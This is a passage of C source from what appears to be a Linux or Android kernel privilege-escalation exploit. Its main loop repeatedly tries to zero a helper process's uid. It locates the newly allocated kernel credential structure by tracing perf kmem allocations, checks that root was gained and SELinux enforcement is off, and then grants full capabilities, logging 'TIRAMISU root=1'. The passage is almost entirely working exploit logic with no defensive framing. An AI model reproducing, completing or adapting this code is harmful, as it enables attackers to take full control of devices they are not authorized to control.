 for (attempt = 0; (unsigned int)attempt < MAX_ATTEMPTS;
       attempt++) {
  struct cred_report rep;
  struct perf_ring tring;
  bool tp = false;
  bool report_ok;
  uint64_t newcred = 0;
  int kmatch = 0;
  struct kmem_ev *evs = NULL;
  uint32_t uid = 0;
  bool readable;
  if (g_kmem_alloc_id != 0 &&
      perf_ring_open(&tring, g_kmem_alloc_id,
       g_helper_pid) == 0) {
   perf_set_filter(&tring, "bytes_req == 168");
   (void)ioctl(tring.fd, PERF_EVENT_IOC_RESET, 0);
   perf_enable(&tring, 1);
   tp = true;
  }
  readable = read_proc_uid(g_helper_pid, &uid);
  if (!readable) {
   logmsg("[+] attempt %d: helper uid unreadable "
        "(already zeroed?)\n", attempt);
  } else if (uid == 0) {
   logmsg("[+] attempt %d: helper uid already 0\n", attempt);
  } else if (run_attempt(cred + 4U, uid, l4port, attempt) != 0) {
   logmsg("[-] attempt %d did not complete\n", attempt);
   if (tp)
    perf_ring_close(&tring);
   continue;
  }
  {
   unsigned int wait;
   uint32_t curuid = 0;
   bool zeroed = false;
   for (wait = 0; wait < 50; wait++) {
    if (wait != 0)
     usleep(5000);
    if (!read_proc_uid(g_helper_pid, &curuid)) {
     zeroed = true;
     break;
    }
    if (curuid == 0) {
     zeroed = true;
     break;
    }
   }
   if (!zeroed)
    logmsg("[!] attempt %d: helper uid not zero after "
         "250 ms\n", attempt);
  }
  {
   helper_trigger();
   report_ok = helper_read_report(&rep, 30000);
   if (tp) {
    perf_enable(&tring, 0);
    if (report_ok) {
     int i, c;
     evs = malloc(sizeof(*evs) * 1024);
     c = evs ? perf_collect(&tring,
              g_kmem_alloc_id,
              evs, 1024) : 0;
     for (i = 0; i < c; i++) {
      if (evs[i].req != CRED_REQ ||
          evs[i].alloc != CRED_ALLOC ||
          evs[i].site !=
       CRED_ALLOC_RET + g_slide ||
          !kernel_ptr(evs[i].ptr))
       continue;
      if (newcred == 0)
       newcred = evs[i].ptr;
      kmatch++;
     }
     free(evs);
     if (kmatch > 1) {
      logmsg("[-] post-setuid cred alloc "
           "ambiguous: %d\n", kmatch);
      newcred = 0;
     }
    }
    perf_ring_close(&tring);
   }
   if (!report_ok) {
    logmsg("[!] attempt %d: no helper report after "
         "30s, retrying read\n", attempt);
    report_ok = helper_read_report(&rep, 20000);
   }
   if (!report_ok) {
    logmsg("[-] attempt %d: no helper report\n",
         attempt);
    break;
   }
   if (rep.setuid_ret == 0 && rep.reuid == 0) {
    int enforce = read_selinux_enforce();
    uint32_t proc_uid = 0xffffffffU;
    bool proc_ok = read_proc_uid(g_helper_pid,
            &proc_uid);
    bool ok = rep.proc_uid_ok &&
       rep.proc_uid == 0 &&
       rep.enforce == 0 &&
       enforce == 0;
    logmsg("[+] child report: setuid(0)=%d "
         "resuid=%d/%d/%d self_proc_ok=%d "
         "self_proc_uid=%u self_enforce=%d "
         "parent_proc_ok=%d parent_proc_uid=%u "
         "parent_enforce=%d\n",
         rep.setuid_ret, rep.ruid, rep.reuid,
         rep.rsuid, rep.proc_uid_ok, rep.proc_uid,
         rep.enforce, proc_ok ? 1 : 0, proc_uid,
         enforce);
    if (rep.proc_uid_ok && rep.proc_uid == 0 &&
        rep.enforce == 0 && enforce == 0) {
     uint64_t cred2 = newcred != 0 ?
        newcred : rep.self_cred;
     logmsg("TIRAMISU root=1 uid=0 enforce=0 "
          "child_report=1 proc_uid=0\n");
     logmsg("[+] post-setuid cred=%#llx "
          "(tracepoint=%d kmatch=%d reg=%#llx)\n",
          (unsigned long long)cred2, tp ? 1 : 0,
          kmatch,
          (unsigned long long)rep.self_cred);
     if (cred2 != 0 &&
         set_all_caps(cred2, l4port,
        attempt * 16) == 0) {
      logmsg("TIRAMISU caps=full root=1 "
           "uid=0 enforce=0 "
           "child_report=1 proc_uid=0\n");
     } else {
      logmsg("[-] caps phase failed\n");
     }
     helper_send('R');
     for (;;)
      pause();
    }
    logmsg("[-] root evidence incomplete: "
         "ok=%d self_proc_ok=%d self_proc_uid=%u "
         "self_enforce=%d parent_proc_ok=%d "
         "parent_proc_uid=%u parent_enforce=%d\n",
         ok ? 1 : 0, rep.proc_uid_ok, rep.proc_uid,
         rep.enforce, proc_ok ? 1 : 0, proc_uid,
         enforce);
   }
   logmsg("[-] attempt %d: setuid(0)=%d/%d\n", attempt,
        rep.setuid_ret, rep.setuid_errno);
  }
 }
 close(l4);
 logmsg("[-] exploit attempts exhausted\n");
 return 5;
}
